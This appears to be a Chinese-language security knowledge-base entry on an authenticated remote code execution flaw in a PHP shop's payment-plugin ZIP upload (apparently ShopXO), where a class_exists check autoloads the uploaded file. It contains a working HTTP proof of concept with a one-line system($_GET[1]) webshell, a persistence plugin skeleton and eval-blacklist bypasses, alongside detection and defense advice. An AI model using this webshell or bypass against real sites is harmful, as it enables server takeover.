---
id: web-generic-file-upload-payment-plugin-class-exists-autoload-rce
title: PHP 商城后台支付插件 ZIP 上传：校验中 class_exists('\payment\name') 触发自动加载，写入即执行
type: scenario
domain: web
path: web/generic/file-upload
technique: payment-plugin-upload-class-exists-autoload-include-rce
tags:
- php
- cms
- mall
- file-upload
- autoload
- class-exists
- webshell
- post-auth
- plugin
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1044
  verified_at: '2026-12-10T14:47:49+08:00'
  notes: 已对照原文与图6至图10核对；UploadHandle写extend/payment后GetPaymentConfig的class_exists触发autoload include，loadClass到includeFile 1.php的调试证据、phpinfo回显与AlipayScanQrcode持久化插件均一致；eval黑名单过滤描述准确
url: /docs/web/generic/file-upload/web-generic-file-upload-payment-plugin-class-exists-autoload-rce/
draft: false
kb_aliases:
- 支付插件上传 getshell
- class_exists 自动加载 RCE
- 上传即执行
- eval 黑名单绕过
- ShopXO 支付插件
---

## 一句话结论

某 PHP 商城后台的支付插件导入把 ZIP 中的 `.php` 写入插件目录后，立刻调用 `GetPaymentConfig()` 检查插件是否合法，而其中 `class_exists('\payment\'.$payment)` 会触发 Composer 自动加载器 include 刚写入的文件——恶意代码在校验阶段就被执行（无需等安装完成）；内容过滤只查 `eval(` 子串，用 `system($_GET[1])` 即可绕过，构造带 `Config/Pay/Respond` 方法的类还能作为持久化插件留存。

## 原理

- **导入流程**：后台 `payment/upload` → `PaymentService::Upload()`（校验上传错误与 MIME 是否 ZIP）→ `UploadHandle()`：
  1. 逐条遍历 ZIP，跳过含 `/.`、`__` 的条目；
  2. 只接受以 `.php` 结尾的条目；
  3. 插件名 = 去掉 `.`、`/`、`\`、`:` 后的文件名，已存在同名插件则跳过；
  4. 读取内容，要求 `strpos($file_content, 'eval(') === false`；
  5. `file_put_contents` 写入 `extend/payment/<name>.php`；
  6. 调用 `GetPaymentConfig($payment)` 做「插件是否合法」校验。
- **为什么上传即执行**：`GetPaymentConfig` 拼出类名 `\payment\<name>` 并 `class_exists($payment)`；Composer 的 autoloader 按 PSR-4 把 `payment\1` 映射到 `extend/payment/1.php` 并 `includeFile()`。被 include 的文件顶层代码（类定义之外）立即执行——即使后续校验失败、文件被 `unlink`，命令已经跑完。原文调试器里可直接看到 `loadClass($class: "payment\1")` → `includeFile(...extend\payment\1.php)`。
- **过滤为什么无效**：只做 `eval(` 子串黑名单，`system`、`assert`、反引号、`preg_replace /e` 等均可执行代码；`eval` 也可以换写法绕过。文件名的 `str_replace(array('.', '/', '\\', ':'))` 只防路径穿越，不影响代码。
- **持久化变体**：若上传的类定义了 `Config`、`Pay`、`Respond` 三个方法，`GetPaymentConfig` 会实例化并调用 `Config()`，返回非 false 后通过 `PaymentLegalCheck`，插件被正式安装；之后访问对应支付/回调入口（`Config/Pay/Respond` 任一处放 `phpinfo()`/命令执行代码）即持续可用。原文的 `AlipayScanQrcode.php` 即以合法类结构落盘并渲染 phpinfo。
- **边界**：需要管理员后台会话；原文以「某开源商城」代称，环境路径显示分析样本为 ShopXO v6.5.0（测试环境版本，非受影响区间声明）。

## 触发条件

- 攻击者已取得商城后台管理员会话。
- 后台支付方式管理具备 ZIP 插件导入功能，`extend/payment/` 目录可写。
- 插件类自动加载已注册（Composer autoload 指向该目录），且上传校验在判定成功/失败前就调用 `class_exists`。

## 利用步骤

1. 制作 ZIP：内含 `1.php`，内容 `<?php system($_GET[1]);?>`（可加合法类结构用于持久化）。
2. 以管理员会话向 `?s=payment/upload&system_type=default&1=whoami` 上传 ZIP（字段名 `file`，Content-Type `application/x-zip-compressed`）。
3. 观察响应：代码在 `class_exists` 自动加载时执行，命令回显（如 whoami）直接出现在 HTTP 响应中；即使响应同时提示「上传失败」，执行已发生。
4. 持久化：改用新插件名上传带 `Config/Pay/Respond` 方法的类文件，待安装成功后在插件列表可见；调用其配置/支付/回调入口执行代码。
5. 授权测试后删除插件文件与记录。

## PoC

```http
POST /admin<random>.php?s=payment/upload&system_type=default&1=whoami HTTP/1.1
Host: <target>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryXXXX

------WebKitFormBoundaryXXXX
Content-Disposition: form-data; name="file"; filename="1.zip"
Content-Type: application/x-zip-compressed

<ZIP: 1.php 内容为 <?php system($_GET[1]);?> >
------WebKitFormBoundaryXXXX--
```

执行链（原文调试证据）：

```text
loadClass($class: "payment\1")
  -> findFile -> includeFile(".../extend/payment/1.php")
  -> 顶层 system($_GET[1]) 执行 -> 响应回显 whoami
```

持久化插件骨架：

```php
<?php
namespace payment;
class MyPlugin {
    public function Config(){ /* payload */ }
    public function Pay($params = []){ /* payload */ }
    public function Respond($params = []){ /* payload */ }
}
```

## 变体与关联

- 与 [[web-generic-file-upload-cms-addon-info-php-zip-installer-rce]] 等「插件 ZIP 安装器」卡的差异：那些靠安装器把 PHP 落到 Web 目录后二次访问执行；本卡的执行点是**校验函数里的 class_exists/autoload**，属于「写文件 + 同请求自动加载」的上传即执行，且即使安装失败也已执行。
- 与 [[web/php/deserialization]] 下依赖 autoload 的反序列化利用不同：这里没有反序列化，直接利用自动加载机制 include 攻击者可控文件。
- 通用模式：审计「上传后立即做 class_exists/method_exists 校验」「new $className()」「call_user_func([$class,...])」的插件/扩展导入逻辑，重点看被 include 的文件能否由上传写入、内容过滤是否只黑名单少数函数。
- 过滤绕过：`eval(` 黑名单可用 `system`、`assert`、`create_function`、反引号等替代；也可用大小写/空白/注释拆分 `eval` 关键字。

## 检测与防御

- 检测：插件目录出现新增 PHP 文件后立即被 include 的行为；上传请求 query 携带奇怪参数且响应体出现命令输出/phpinfo；支付插件目录文件内容含 `system`、`assert`、`$_GET` 等危险特征。
- 防御：上传校验与被包含分离——先落临时目录、校验内容与结构、通过后再原子移动到 autoload 路径；内容过滤改白名单（仅允许插件类所需语法）或对插件签名校验；后台插件导入增加二次确认与审计；`extend/payment` 目录设置只读并在部署时预置允许列表。
